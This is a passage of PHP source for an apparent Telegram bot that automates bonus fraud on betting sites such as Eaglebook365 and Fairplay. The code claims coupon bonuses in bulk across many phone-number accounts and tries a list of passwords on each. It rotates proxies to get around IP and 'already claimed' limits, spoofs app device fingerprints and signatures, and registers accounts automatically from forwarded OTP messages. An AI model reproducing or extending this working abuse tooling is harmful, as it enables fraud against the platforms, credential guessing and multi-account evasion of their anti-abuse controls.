            CURLOPT_HTTPHEADER => apkHeaders(true, $token, $cfg['key'], $fp),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_TIMEOUT => 10,
            CURLOPT_CONNECTTIMEOUT => 5,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chInfo, $proxy);
        $rawInfo = curl_exec($chInfo);
        curl_close($chInfo);
        $jsonInfo = ($rawInfo !== false && $rawInfo !== '') ? json_decode((string)$rawInfo, true) : null;
        if (is_array($jsonInfo)) {
            $balAmount = extractNumericBalanceAmount($jsonInfo);
        }
    }

    if ($balAmount !== null && $balAmount >= 400.0) {
        @unlink($cookieJar);
        return [
            'ok' => false,
            'already_claimed_id' => true,
            'retry_proxy' => false,
            'reason' => 'ALREADY ₹' . rtrim(rtrim(number_format($balAmount, 2, '.', ''), '0'), '.') . ' (BONUS ALREADY CLAIMED)',
            'proxy_label' => formatProxyLabelForLog($proxy),
        ];
    }

    $claimUrl = $cfg['claim_bonus'] ?? (rtrim((string)$cfg['base_api'], '/') . '/claim-bonus');
    $claimPayloads = [
        [
            'code' => (string)$couponCode,
            'coupon_code' => (string)$couponCode,
            'source' => 'apk',
            'platform' => $fp['platform'],
            'is_apk' => true,
            'app' => true,
            'package' => $cfg['apk_package'] ?? 'com.eaglebook365.app',
            'device_id' => $fp['device_id'],
            'install_id' => $fp['install_id'],
            'fingerprint' => $fp['fingerprint'],
            'app_version' => $fp['app_version'],
            'version_code' => $fp['version_code'],
            'app_signature' => $fp['app_signature'],
        ],
    ];

    $codeClaim = 0;
    $errClaim = '';
    $jsonClaim = null;
    $rawClaim = '';

    foreach ($claimPayloads as $cPayload) {
        $chClaim = curl_init($claimUrl);
        curl_setopt_array($chClaim, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($cPayload),
            CURLOPT_HTTPHEADER => apkHeaders(true, $token, $cfg['key'], $fp),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chClaim, $proxy);
        $rawClaim = (string)curl_exec($chClaim);
        $codeClaim = (int)curl_getinfo($chClaim, CURLINFO_HTTP_CODE);
        $errClaim = curl_error($chClaim);
        curl_close($chClaim);
        $jsonClaim = ($rawClaim !== '') ? json_decode($rawClaim, true) : null;
        if ($codeClaim > 0) break;
    }
    @unlink($cookieJar);

    if ($errClaim !== '' || $codeClaim === 0 || $codeClaim === 407 || $codeClaim === 502 || $codeClaim === 503 || $codeClaim === 504) {
        return [
            'ok' => false,
            'already_claimed_id' => false,
            'retry_proxy' => true,
            'reason' => 'CLAIM PROXY/NET ERR',
            'proxy_label' => formatProxyLabelForLog($proxy),
        ];
    }

    $msgClaim = is_array($jsonClaim) ? trim((string)($jsonClaim['message'] ?? $jsonClaim['msg'] ?? $jsonClaim['error'] ?? '')) : '';
    if ($msgClaim === '' && $rawClaim !== '') {
        $plainTxt = trim(strip_tags($rawClaim));
        if ($plainTxt !== '') $msgClaim = substr($plainTxt, 0, 48);
    }

    $explicitClaimFail = is_array($jsonClaim) && (
        (isset($jsonClaim['success']) && $jsonClaim['success'] === false) ||
        (isset($jsonClaim['status']) && in_array(strtolower((string)$jsonClaim['status']), ['false', 'error', 'fail', 'failed', '0'], true))
    );

    $alreadyClaimedMsg = (
        stripos($msgClaim, 'already') !== false ||
        stripos($msgClaim, 'claimed') !== false ||
        stripos($msgClaim, 'redeemed') !== false ||
        stripos($msgClaim, 'limit reached') !== false ||
        stripos($msgClaim, 'max') !== false
    );

    $ipBlockedMsg = (
        stripos($msgClaim, 'ip') !== false &&
        (stripos($msgClaim, 'already') !== false || stripos($msgClaim, 'limit') !== false || stripos($msgClaim, 'block') !== false || stripos($msgClaim, 'used') !== false)
    );

    $claimOk = ($codeClaim >= 200 && $codeClaim < 300) && !$explicitClaimFail && !$ipBlockedMsg && !$alreadyClaimedMsg && (
        !empty($jsonClaim['success'])
        || (!empty($jsonClaim['status']) && in_array(strtolower((string)$jsonClaim['status']), ['success', 'ok', 'true', '1', 'claimed'], true))
        || (stripos($msgClaim, 'claim') !== false && stripos($msgClaim, 'fail') === false && stripos($msgClaim, 'invalid') === false && stripos($msgClaim, 'install') === false)
        || (stripos($msgClaim, 'bonus') !== false && stripos($msgClaim, 'fail') === false && stripos($msgClaim, 'install') === false)
    );

    if ($claimOk) {
        $detail = $msgClaim !== '' ? substr($msgClaim, 0, 28) : ('CLAIMED:' . $couponCode);
        return [
            'ok' => true,
            'already_claimed_id' => false,
            'retry_proxy' => false,
            'reason' => $detail,
            'proxy_label' => formatProxyLabelForLog($proxy),
        ];
    }

    if ($alreadyClaimedMsg || ($balAmount !== null && $balAmount >= 400.0)) {
        return [
            'ok' => false,
            'already_claimed_id' => true,
            'retry_proxy' => false,
            'reason' => $msgClaim !== '' ? substr($msgClaim, 0, 28) : 'BONUS ALREADY CLAIMED',
            'proxy_label' => formatProxyLabelForLog($proxy),
        ];
    }

    $reason = $msgClaim !== '' ? ($codeClaim . ':' . substr($msgClaim, 0, 32)) : ('CLAIM HTTP ' . $codeClaim);
    return [
        'ok' => false,
        'already_claimed_id' => false,
        'retry_proxy' => $ipBlockedMsg,
        'reason' => $reason,
        'proxy_label' => formatProxyLabelForLog($proxy),
    ];
}

function handleAdminClaimBonusStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    $siteKey = getUserSelectedSite($uid);
    setState($uid, [
        'step' => 'awaiting_bonus_code',
        'site' => $siteKey,
    ]);
    send_premium($chat_id, [
        ['🎁', null], [" CLAIM BONUS (" . strtoupper($siteKey) . ")\n\n", null],
        ["COUPON CODE BHEJEIN (EXAMPLE: ", null], ['bblwin400', null, 'code'], ["):", null],
    ], cancelKeyboard());
}

function handleAdminBonusCodeInput($uid, $chat_id, $text) {
    if (!isAdmin($uid)) return;
    $code = trim((string)$text);
    if ($code === '') {
        send_premium($chat_id, [['❌', null], [' COUPON CODE KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid) ?: [];
    setState($uid, [
        'step' => 'awaiting_bonus_ids',
        'site' => $st['site'] ?? getUserSelectedSite($uid),
        'bonus_code' => $code,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" COUPON CODE: ", null], [$code, null, 'code'],
        ["\n\n📱 ", null], ["JIN IDS ME CLAIM KARNA HAI UNKE NUMBERS BHEJEIN (TEXT YA .TXT FILE):", null],
    ], cancelKeyboard());
}

function handleAdminBonusIdsInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT IDS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid) ?: [];
    setState($uid, [
        'step' => 'awaiting_bonus_passes',
        'site' => $st['site'] ?? getUserSelectedSite($uid),
        'bonus_code' => $st['bonus_code'] ?? '',
        'bonus_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " IDS\n\n", null],
        ['🔑', null], [" AB PASSWORDS BHEJEIN (LINE BY LINE TEXT YA .TXT FILE — AUTO-TRY HOGA):", null],
    ], cancelKeyboard());
}

function pickProxyForClaim(&$reusableProxies, &$exhaustedProxies, &$usedProxies, $fallbackIdx = 0) {
    while (!empty($reusableProxies)) {
        $cand = array_shift($reusableProxies);
        if (!isset($exhaustedProxies[$cand])) {
            return $cand;
        }
    }
    $pool = loadSavedProxies();
    if (empty($pool)) return null;
    $total = count($pool);
    $start = ((int)$fallbackIdx) % $total;
    for ($k = 0; $k < $total; $k++) {
        $cand = $pool[($start + $k) % $total];
        if (!isset($exhaustedProxies[$cand]) && !isset($usedProxies[$cand])) {
            $usedProxies[$cand] = true;
            return $cand;
        }
    }
    for ($k = 0; $k < $total; $k++) {
        $cand = $pool[($start + $k) % $total];
        if (!isset($exhaustedProxies[$cand])) {
            return $cand;
        }
    }
    return null;
}

function runAdminBulkClaimBonus($uid, $chat_id, $phones, $passwords, $couponCode, $site = 'eaglebook365') {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    clearState($uid);

    $coupon = trim((string)$couponCode);
    $total = count($phones);
    $proxyPool = loadSavedProxies();
    $usedProxies = [];
    $reusableProxies = [];
    $exhaustedProxies = [];

    $statusMsg = send_premium($chat_id, [
        ['🎁', null], [" CLAIMING ", null], [$coupon, null, 'code'], [" FOR $total IDS...\n\n", null],
        ['⏳', null], [" PROGRESS: 0/$total", null],
    ]);
    $statusMid = $statusMsg['result']['message_id'] ?? null;

    $rows = [];
    $claimedPhones = [];
    $notClaimedPhones = [];
    $okCount = 0;
    $failCount = 0;
    $lastEdit = 0.0;

    foreach ($phones as $idx => $phone) {
        $orderedPasses = $passwords;
        if (isset($passwords[$idx]) && trim((string)$passwords[$idx]) !== '') {
            $firstPass = trim((string)$passwords[$idx]);
            $orderedPasses = array_values(array_unique(array_merge([$firstPass], $passwords)));
        }

        $claimed = false;
        $lastErr = 'LOGIN FAIL';
        $finalPxLabel = 'DIRECT';
        $keepProxyForNextId = null;

        $maxProxyAttempts = max(1, count($proxyPool) + 2);
        for ($pTry = 0; $pTry < $maxProxyAttempts; $pTry++) {
            $px = pickProxyForClaim($reusableProxies, $exhaustedProxies, $usedProxies, $idx + $pTry);
            $finalPxLabel = formatProxyLabelForLog($px);
            $needAnotherProxy = false;
            $alreadyClaimedIdSeen = false;

            foreach ($orderedPasses as $tryPass) {
                $res = claimBonusSingleAccount($phone, $tryPass, $coupon, $px, $siteKey);
                if (!empty($res['ok'])) {
                    $claimed = true;
                    $finalPxLabel = $res['proxy_label'] ?? $finalPxLabel;
                    if ($px) {
                        $exhaustedProxies[$px] = true;
                    }
                    $okCount++;
                    $claimedPhones[] = $phone . ' | ' . $tryPass . ' | ' . $coupon . ' | ' . ($res['reason'] ?? 'CLAIMED');
                    $rows[] = [
                        'phone' => $phone,
                        'ok' => true,
                        'label' => $coupon . ' [' . $finalPxLabel . '] -> ' . ($res['reason'] ?? 'CLAIMED'),
                    ];
                    break;
                }

                $lastErr = $res['reason'] ?: 'LOGIN FAIL';
                if (!empty($res['already_claimed_id'])) {
                    $alreadyClaimedIdSeen = true;
                    if ($px && !isset($exhaustedProxies[$px])) {
                        $keepProxyForNextId = $px;
                    }
                    break;
                }

                if (!empty($res['retry_proxy'])) {
                    $needAnotherProxy = true;
                }
            }

            if ($claimed || $alreadyClaimedIdSeen) break;
            if (!$needAnotherProxy || empty($proxyPool)) break;
        }

        if ($keepProxyForNextId && !isset($exhaustedProxies[$keepProxyForNextId])) {
            array_unshift($reusableProxies, $keepProxyForNextId);
        }

        if (!$claimed) {
            $failCount++;
            $notClaimedPhones[] = $phone . ' | ' . $lastErr;
            $rows[] = [
                'phone' => $phone,
                'ok' => false,
                'label' => $lastErr . ' [' . $finalPxLabel . ']',
            ];
        }

        $doneNow = $idx + 1;
        $now = microtime(true);
        if ($statusMid && (($now - $lastEdit) >= 1.5 || $doneNow === $total)) {
            $lastEdit = $now;
            edit_premium($chat_id, $statusMid, [
                ['🎁', null], [" CLAIMING ", null], [$coupon, null, 'code'], [" FOR $total IDS...\n\n", null],
                ['📊', null], [" PROGRESS: $doneNow/$total | CLAIMED: $okCount | NOT CLAIMED: $failCount", null],
            ]);
        }
    }

    if ($statusMid) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $statusMid]);
    }

    $chunks = array_chunk($rows, PAGE_SIZE);
    $totalChunks = count($chunks);
    foreach ($chunks as $cIdx => $chunkRows) {
        $parts = [
            ['🎁', null], [" CLAIM BONUS RESULT (" . ($cIdx + 1) . "/{$totalChunks})\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['🌐', null], [" SITE: ", null], [strtoupper($siteKey), null, 'code'], [" | CODE: ", null], [$coupon, null, 'code'], ["\n", null],
            ['📊', null], [" TOTAL: $total | ", null],
            ['✅', null], [" CLAIMED: $okCount | ", null],
            ['❌', null], [" NOT CLAIMED: $failCount\n\n", null],
        ];
        foreach ($chunkRows as $r) {
            $parts[] = ['⭐', null];
            $parts[] = [" " . $r['phone'] . " ", null];
            if ($r['ok']) {
                $parts[] = ['✅', null];
                $parts[] = [" ", null];
                $parts[] = [$r['label'], null, 'code'];
                $parts[] = ["\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            }
        }
        send_premium($chat_id, $parts, ($cIdx === $totalChunks - 1) ? mainMenuKeyboard($uid) : null);
    }

    $claimedFile = DATA_DIR . '/bonus_claimed_' . $uid . '_' . time() . '.txt';
    file_put_contents($claimedFile, empty($claimedPhones) ? '' : (implode("\n", $claimedPhones) . "\n"));
    sendDocument($chat_id, $claimedFile, "✅ <b>Bonus Claimed IDs</b> (" . count($claimedPhones) . ")\nCoupon: <code>" . htmlspecialchars($coupon, ENT_QUOTES, 'UTF-8') . "</code>", $uid);
    @unlink($claimedFile);

    $notClaimedFile = DATA_DIR . '/bonus_not_claimed_' . $uid . '_' . time() . '.txt';
    file_put_contents($notClaimedFile, empty($notClaimedPhones) ? '' : (implode("\n", $notClaimedPhones) . "\n"));
    sendDocument($chat_id, $notClaimedFile, "❌ <b>Bonus Not Claimed IDs</b> (" . count($notClaimedPhones) . ")\nCoupon: <code>" . htmlspecialchars($coupon, ENT_QUOTES, 'UTF-8') . "</code>", $uid);
    @unlink($notClaimedFile);
}

/* ================= PERMANENT ACCOUNT & WITHDRAW PASSWORDS ================= */

function getUserPasswords($uid) {
    $db = loadJson('passwords.json', []);
    $entry = $db[(string)$uid] ?? [];
    $accPass = is_string($entry['account_password'] ?? null) ? trim($entry['account_password']) : '';
    $wdPass  = is_string($entry['withdraw_password'] ?? null) ? trim($entry['withdraw_password']) : '';
    return [
        'account_password' => $accPass,
        'withdraw_password' => $wdPass,
    ];
}

function saveUserPasswords($uid, $accountPassword = null, $withdrawPassword = null) {
    $db = loadJson('passwords.json', []);
    $curr = $db[(string)$uid] ?? ['account_password' => '', 'withdraw_password' => ''];
    if ($accountPassword !== null && trim((string)$accountPassword) !== '') {
        $curr['account_password'] = trim((string)$accountPassword);
    }
    if ($withdrawPassword !== null && trim((string)$withdrawPassword) !== '') {
        $curr['withdraw_password'] = trim((string)$withdrawPassword);
    }
    $db[(string)$uid] = $curr;
    saveJson('passwords.json', $db);
    return $curr;
}

function isValidWithdrawPassword($pass) {
    $p = trim((string)$pass);
    return $p !== '' && strpos($p, '@') !== false;
}

/* ================= OTP BOT AUTO-REGISTER FLOW ================= */

function getOtpBotConfig($uid) {
    $db = loadJson('otp_bot_cfg.json', []);
    $u = $db[(string)$uid] ?? [];
    return [
        'otp_bot_username' => strtolower(ltrim(trim((string)($u['otp_bot_username'] ?? '')), '@')),
        'password' => trim((string)($u['password'] ?? 'Imran@8090')),
        'last_phone' => cleanPhone($u['last_phone'] ?? '') ?: '',
    ];
}

function saveOtpBotConfig($uid, $cfg) {
    $db = loadJson('otp_bot_cfg.json', []);
    $db[(string)$uid] = $cfg;
    saveJson('otp_bot_cfg.json', $db);
}

function extractOtpFlexible($text) {
    $t = (string)$text;
    if (preg_match('/\bOTP\b[^\d]{0,15}(\d{4,6})\b/i', $t, $m)) return $m[1];
    if (preg_match('/\b(\d{4,6})\b[^\w]{0,15}\bOTP\b/i', $t, $m)) return $m[1];
    if (preg_match('/Your OTP is (\d{4,6})/i', $t, $m)) return $m[1];
    if (preg_match('/\b(\d{4,6})\b/', $t, $m)) return $m[1];
    return null;
}

function extractFirstPhoneFlexible($text) {
    if (preg_match_all('/(?:\+91|91|0)?([6-9]\d{9})/', (string)$text, $m)) {
        foreach ($m[1] as $cand) {
            $p = cleanPhone($cand);
            if ($p) return $p;
        }
    }
    return null;
}

function handleOtpBotFeedMessage($uid, $chat_id, $msg, $text) {
    $cfg = getOtpBotConfig($uid);
    $fromUsername = strtolower((string)(
        $msg['forward_from']['username'] ??
        $msg['forward_sender_name'] ??
        $msg['via_bot']['username'] ??
        $msg['from']['username'] ?? ''
    ));

    if ($cfg['otp_bot_username'] !== '' && $fromUsername !== $cfg['otp_bot_username']) {
        if (!preg_match('/(?:\+91|91|0)?[6-9]\d{9}/', $text)) {
            return false;
        }
    }

    $phone = extractFirstPhoneFlexible($text);
    $otp = extractOtpFlexible($text);

    if ($otp && $phone && strpos($phone, $otp) !== false && strlen($otp) >= 4) {
        $otp = null;
    }

    if ($phone) {
        $cfg['last_phone'] = $phone;
        saveOtpBotConfig($uid, $cfg);
    } elseif ($cfg['last_phone'] !== '') {
        $phone = $cfg['last_phone'];
    }

    if (!$phone) return false;

    if (!$otp) {
        send_premium($chat_id, [
            ['📱', null], [" NUMBER CAPTURED: ", null], [$phone, null, 'code'],
            [" — WAITING FOR OTP...", null],
        ]);
        return true;
    }

    if (isPhoneRegistered($uid, $phone)) {
        send_premium($chat_id, [
            ['⚠️', null], [" ALREADY REGISTERED: ", null], [$phone, null, 'code'],
        ]);
        return true;
    }

    $siteKey = getUserSelectedSite($uid);
    $regPass = $cfg['password'] !== '' ? $cfg['password'] : (getUserPasswords($uid)['account_password'] ?: 'Imran@8090');
    $px = getNextProxyFromPool();
    $pxLabel = formatProxyLabelForLog($px);

    $ch = buildRegisterHandle($phone, $otp, $regPass, $px, $siteKey);
    $r = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    $j = json_decode((string)$r, true);
    $userId = $j['data']['userid'] ?? $j['data']['user_id'] ?? $j['userid'] ?? null;
    $regOk = ($code >= 200 && $code < 300) && (!empty($userId) || !empty($j['success']) || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1'])));

    if ($regOk) {
        $finalUserId = $userId ?: (strtoupper($siteKey) . '_' . $phone);
        saveAccount($uid, $phone, $finalUserId, $siteKey);
        logAccount($phone, $finalUserId, $uid, $regPass, $pxLabel, $siteKey);
        send_premium($chat_id, [
            ['✅', null], [" REGISTERED (" . strtoupper($siteKey) . ")\n", null],
            ['📱', null], [" PHONE: ", null], [$phone, null, 'code'], ["\n", null],
            ['🔢', null], [" OTP: ", null], [$otp, null, 'code'], ["\n", null],
            ['🔑', null], [" PASS: ", null], [$regPass, null, 'code'], ["\n", null],
            ['🆔', null], [" ID: ", null], [$finalUserId, null, 'code'],
        ], mainMenuKeyboard($uid));
    } else {
        $errMsg = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ('HTTP ' . $code)));
        send_premium($chat_id, [
            ['❌', null], [" REG FAILED: ", null], [$phone, null, 'code'],
            [" (" . $errMsg . ")", null],
        ], mainMenuKeyboard($uid));
    }
    return true;
}

/* ================= KEYBOARDS ================= */

function mainMenuKeyboard($uid = 0) {
    $rows = [
        [['text'=>math_font('CREATE ACCOUNT'),'style'=>'success'], ['text'=>math_font('AUTO MODE'),'style'=>'primary']],
        [['text'=>math_font('MY ACCOUNTS'),'style'=>'primary'], ['text'=>math_font('CHANGE PASSWORD'),'style'=>'primary']],
    ];
    if (isAdmin($uid)) {
        $rows[] = [
            ['text'=>math_font('CHECK BALANCE'),'style'=>'success'],
            ['text'=>math_font('FORGET PASSWORD'),'style'=>'danger'],
        ];
        $rows[] = [
            ['text'=>math_font('FIRE BALANCE'),'style'=>'success'],
            ['text'=>math_font('SEND OTP'),'style'=>'primary'],
        ];
        $rows[] = [
            ['text'=>math_font('CHANGE PASS'),'style'=>'danger'],
            ['text'=>math_font('PASS CHANGE'),'style'=>'danger'],
        ];
        $rows[] = [
            ['text'=>math_font('CLAIM BONUS'),'style'=>'success'],
            ['text'=>math_font('RESTORE ACCOUNTS'),'style'=>'success'],
        ];
        $rows[] = [
            ['text'=>math_font('ADD PROXY'),'style'=>'primary'],
            ['text'=>math_font('REMOVE OLD PROXY'),'style'=>'danger'],
        ];
    }
    return ['keyboard'=>$rows, 'resize_keyboard'=>true];
}

function siteSelectKeyboard($selectedSite = DEFAULT_SITE) {
    $cur = normalizeSiteKey($selectedSite);
    return [
        'keyboard' => [
            [
                ['text' => math_font(($cur === 'fairplay' ? '✅ ' : '') . 'FAIRPLAY'), 'style' => ($cur === 'fairplay' ? 'success' : 'primary')],
                ['text' => math_font(($cur === 'eaglebook365' ? '✅ ' : '') . 'EAGLEBOOK365'), 'style' => ($cur === 'eaglebook365' ? 'success' : 'primary')],
            ],
            [
                ['text' => math_font('CANCEL'), 'style' => 'danger'],
            ],
        ],
        'resize_keyboard' => true,
    ];
}

function cancelKeyboard() {
    return ['keyboard'=>[[['text'=>math_font('CANCEL'),'style'=>'danger']]],'resize_keyboard'=>true];
}

function forceJoinKeyboard($channels) {
    $rows = [];
    foreach ($channels as $i => $ch)
        $rows[] = [['text'=>math_font('JOIN CHANNEL'),'url'=>$ch['invite_url'],'style'=>($i%2===0?'danger':'primary')]];
    $rows[] = [['text'=>math_font('CHECK MEMBERSHIP'),'callback_data'=>'check_membership','style'=>'success']];
    return ['inline_keyboard'=>$rows];
}

function getSettings() { return loadJson('settings.json', ['channels'=>[],'maintenance'=>false]); }
function getUsers(){ return loadJson('users.json', []); }
function saveUsers($u){ return saveJson('users.json', $u); }
function getStates(){ return loadJson('states.json', []); }
function saveStates($s){ return saveJson('states.json', $s); }
function getVerified(){ return loadJson('verified.json', []); }
function saveVerified($v){ return saveJson('verified.json', $v); }
function getState($uid){ $s = getStates(); return $s[$uid] ?? null; }
function setState($uid, $s){ $a = getStates(); $a[$uid] = $s; saveStates($a); }
function clearState($uid){ $a = getStates(); unset($a[$uid]); saveStates($a); }

function setVerified($uid, $v = true){
    $a = getVerified();
    if ($v) $a[$uid] = time(); else unset($a[$uid]);
    saveVerified($a);
}

function ensureUser($uid, $name = '', $username = '') {
    $u = getUsers();
    if (!isset($u[$uid])) {
        $u[$uid] = ['id'=>$uid,'name'=>$name,'username'=>$username,'joined_at'=>date('Y-m-d H:i:s')];
        saveUsers($u);
    } else {
        $changed = false;
        if ($name !== '' && ($u[$uid]['name'] ?? '') !== $name) { $u[$uid]['name'] = $name; $changed = true; }
        if ($username !== '' && ($u[$uid]['username'] ?? '') !== $username) { $u[$uid]['username'] = $username; $changed = true; }
        if ($changed) saveUsers($u);
    }
}

function getUser($uid){ $u = getUsers(); return $u[$uid] ?? null; }
function accountsFile($uid) { return DATA_DIR . '/accounts_' . $uid . '.txt'; }

function saveAccount($uid, $phone, $userId, $site = null) {
    $cleanPh = cleanPhone($phone) ?: trim((string)$phone);
    if ($cleanPh === '' || isPhoneRegistered($uid, $cleanPh)) return false;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    $line = $cleanPh . ($siteKey !== DEFAULT_SITE ? (' | ' . strtoupper($siteKey)) : '') . "\n";
    file_put_contents(accountsFile($uid), $line, FILE_APPEND | LOCK_EX);
    return true;
}

function getAccountCount($uid) {
    $f = accountsFile($uid);
    if (!file_exists($f)) return 0;
    $seen = [];
    foreach (file($f) as $line) {
        $parts = explode('|', trim($line));
        $savedPhone = cleanPhone($parts[0] ?? '') ?: trim($parts[0] ?? '');
        if ($savedPhone !== '') $seen[$savedPhone] = true;
    }
    return count($seen);
}

function isPhoneRegistered($uid, $phone) {
    $target = cleanPhone($phone) ?: trim((string)$phone);
    if ($target === '') return false;
    $f = accountsFile($uid);
    if (!file_exists($f)) return false;
    foreach (file($f) as $line) {
        $parts = explode('|', trim($line));
        $savedPhone = cleanPhone($parts[0] ?? '') ?: trim($parts[0] ?? '');
        if ($savedPhone === $target) return true;
    }
    return false;
}

/* ================= ADMIN RESTORE ACCOUNTS ================= */

function handleAdminRestoreStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, [
        'step' => 'awaiting_restore_bulk',
        'restore_phones' => [],
        'restore_files_count' => 0,
    ]);
    send_premium($chat_id, [
        ['♻️', null], [" ADMIN RESTORE ACCOUNTS\n\n", null],
        ["BULK NUMBERS WAALI EK YA ZYADA .TXT FILES YA TEXT BHEJEIN.\n", null],
        ["SAARE UNIQUE NUMBERS DEDUPLICATE HO KAR MY ACCOUNTS ME SAVE HONGE.\n\n", null],
        ["JAB SAARI FILES BHEJ DEIN TO ", null], ['DONE', null, 'code'], [" LIKH KAR BHEJEIN:", null],
    ], cancelKeyboard());
}

function finalizeAdminRestoreAccounts($uid, $chat_id, $collectedPhones, $filesCount, $site = null) {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    clearState($uid);

    $uniqueBatch = [];
    foreach ($collectedPhones as $rawPh) {
        $p = cleanPhone($rawPh);
        if ($p && !isset($uniqueBatch[$p])) {
            $uniqueBatch[$p] = $p;
        }
    }

    $addedCount = 0;
    $skippedDupCount = 0;
    $allUniqueOrdered = [];

    $accPath = accountsFile($uid);
    if (file_exists($accPath)) {
        foreach (file($accPath) as $line) {
            $parts = explode('|', trim($line));
            $existingPh = cleanPhone($parts[0] ?? '') ?: trim($parts[0] ?? '');
            if ($existingPh !== '' && !in_array($existingPh, $allUniqueOrdered, true)) {
                $allUniqueOrdered[] = $existingPh;
            }
        }
    }

    foreach ($uniqueBatch as $p) {
        if (isPhoneRegistered($uid, $p)) {
            $skippedDupCount++;
        } else {
            saveAccount($uid, $p, 'RESTORED_' . $p, $siteKey);
            $addedCount++;
            if (!in_array($p, $allUniqueOrdered, true)) {
                $allUniqueOrdered[] = $p;
            }
        }
    }

    $cleanLines = [];
    foreach ($allUniqueOrdered as $up) {
        $cleanLines[] = $up . "\n";
    }
    file_put_contents($accPath, implode('', $cleanLines), LOCK_EX);

    $exportFile = DATA_DIR . '/restored_unique_' . $uid . '_' . time() . '.txt';
    file_put_contents($exportFile, implode("\n", $allUniqueOrdered) . (empty($allUniqueOrdered) ? '' : "\n"));
    sendDocument($chat_id, $exportFile, "♻️ <b>Restored Unique Accounts</b> (" . count($allUniqueOrdered) . ")\nAdded New: <b>{$addedCount}</b> | Duplicates Removed: <b>{$skippedDupCount}</b>", $uid);
    @unlink($exportFile);

    send_premium($chat_id, [
        ['✅', null], [" RESTORE COMPLETE\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📁', null], [" FILES PROCESSED: {$filesCount}\n", null],
        ['➕', null], [" NEW UNIQUE SAVED: {$addedCount}\n", null],
        ['♻️', null], [" DUPLICATES REMOVED: {$skippedDupCount}\n", null],
        ['💼', null], [" TOTAL MY ACCOUNTS: " . getAccountCount($uid) . "\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function handleAdminRestoreInput($uid, $chat_id, $rawTextOrContent, $isFile = false) {
    if (!isAdmin($uid)) return;
    $st = getState($uid) ?: [];
    $pool = is_array($st['restore_phones'] ?? null) ? $st['restore_phones'] : [];
    $filesCount = (int)($st['restore_files_count'] ?? 0);

    $trimmedUpper = mb_strtoupper(trim((string)$rawTextOrContent), 'UTF-8');
    if (!$isFile && in_array($trimmedUpper, ['DONE', 'SAVE', 'FINISH'], true)) {
        finalizeAdminRestoreAccounts($uid, $chat_id, $pool, $filesCount, $st['site'] ?? null);
        return;
    }

    $extracted = extractPhonesFromBulkText($rawTextOrContent);
    if (empty($extracted)) {
        send_premium($chat_id, [
            ['❌', null], [" NO VALID 10-DIGIT NUMBERS FOUND.\n", null],
            ["BULK .TXT FILE / TEXT BHEJEIN YA ", null], ['DONE', null, 'code'], [" LIKHEIN:", null],
        ], cancelKeyboard());
        return;
    }

    foreach ($extracted as $p) {
        if (!in_array($p, $pool, true)) {
            $pool[] = $p;
        }
    }
    if ($isFile) $filesCount++;

    setState($uid, [
        'step' => 'awaiting_restore_bulk',
        'site' => $st['site'] ?? null,
        'restore_phones' => $pool,
        'restore_files_count' => $filesCount,
    ]);

    send_premium($chat_id, [
        ['📥', null], [" COLLECTED SO FAR: " . count($pool) . " UNIQUE NUMBERS\n", null],
        ['📁', null], [" FILES ADDED: {$filesCount}\n\n", null],
        ["AUR FILE BHEJNI HO TO BHEJEIN, WARNA ", null], ['DONE', null, 'code'], [" LIKH KAR SAVE KAREIN:", null],
    ], cancelKeyboard());
}

function checkForceJoin($uid, $force = false) {
    if (isAdmin($uid)) return true;
    $v = getVerified(); $last = isset($v[$uid]) ? (is_numeric($v[$uid]) ? (int)$v[$uid] : 0) : 0;
    if (!$force && $last > 0 && (time() - $last) < JOIN_CACHE_TTL) return true;
    $channels = getSettings()['channels'] ?? [];
    if (empty($channels)) { setVerified($uid, true); return true; }

    $mh = curl_multi_init(); $hs = [];
    foreach ($channels as $i => $ch) {
        $c = curl_init(API_BASE . 'getChatMember');
        curl_setopt_array($c, [
            CURLOPT_RETURNTRANSFER=>true, CURLOPT_POST=>true,
            CURLOPT_POSTFIELDS=>json_encode(['chat_id'=>$ch['chat_id'],'user_id'=>$uid]),
            CURLOPT_HTTPHEADER=>['Content-Type: application/json'],
            CURLOPT_TIMEOUT=>4, CURLOPT_SSL_VERIFYPEER=>false,
        ]);
        curl_multi_add_handle($mh, $c); $hs[$i] = $c;
    }
    $active = null;
    do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);
    $ok = true;
    foreach ($hs as $c) {
        $res = json_decode((string)curl_multi_getcontent($c), true);
